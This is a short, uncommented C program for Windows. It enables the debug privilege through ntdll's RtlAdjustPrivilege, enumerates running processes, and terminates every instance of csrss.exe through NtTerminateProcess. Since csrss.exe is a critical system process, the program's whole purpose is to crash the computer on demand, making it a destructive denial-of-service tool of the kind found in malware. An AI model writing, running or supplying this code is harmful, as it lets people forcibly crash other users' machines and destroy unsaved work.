#include <windows.h>
#include <tlhelp32.h>

typedef LONG NTSTATUS;
typedef NTSTATUS (NTAPI *pfnRtlAdjustPrivilege)(ULONG, BOOLEAN, BOOLEAN, PBOOLEAN);
typedef NTSTATUS (NTAPI *pfnNtTerminateProcess)(HANDLE, NTSTATUS);

#define SE_DEBUG_PRIVILEGE 20

int main(void) {
    BOOLEAN bEnabled = FALSE;
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (hNtdll == NULL) return 1;

    pfnRtlAdjustPrivilege RtlAdjustPrivilege =
        (pfnRtlAdjustPrivilege)GetProcAddress(hNtdll, "RtlAdjustPrivilege");
    pfnNtTerminateProcess NtTerminateProcess =
        (pfnNtTerminateProcess)GetProcAddress(hNtdll, "NtTerminateProcess");

    if (RtlAdjustPrivilege == NULL || NtTerminateProcess == NULL) return 1;

    RtlAdjustPrivilege(SE_DEBUG_PRIVILEGE, TRUE, FALSE, &bEnabled);

    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) {
        return 1;
    }

    PROCESSENTRY32W pe = { sizeof(pe) };
    if (Process32FirstW(hSnap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, L"csrss.exe") == 0) {
                HANDLE hProc = OpenProcess(PROCESS_TERMINATE, FALSE, pe.th32ProcessID);
                if (hProc) {
                    NtTerminateProcess(hProc, 0);
                    CloseHandle(hProc);
                }
            }
        } while (Process32NextW(hSnap, &pe));
    }
    CloseHandle(hSnap);
    return 0;
}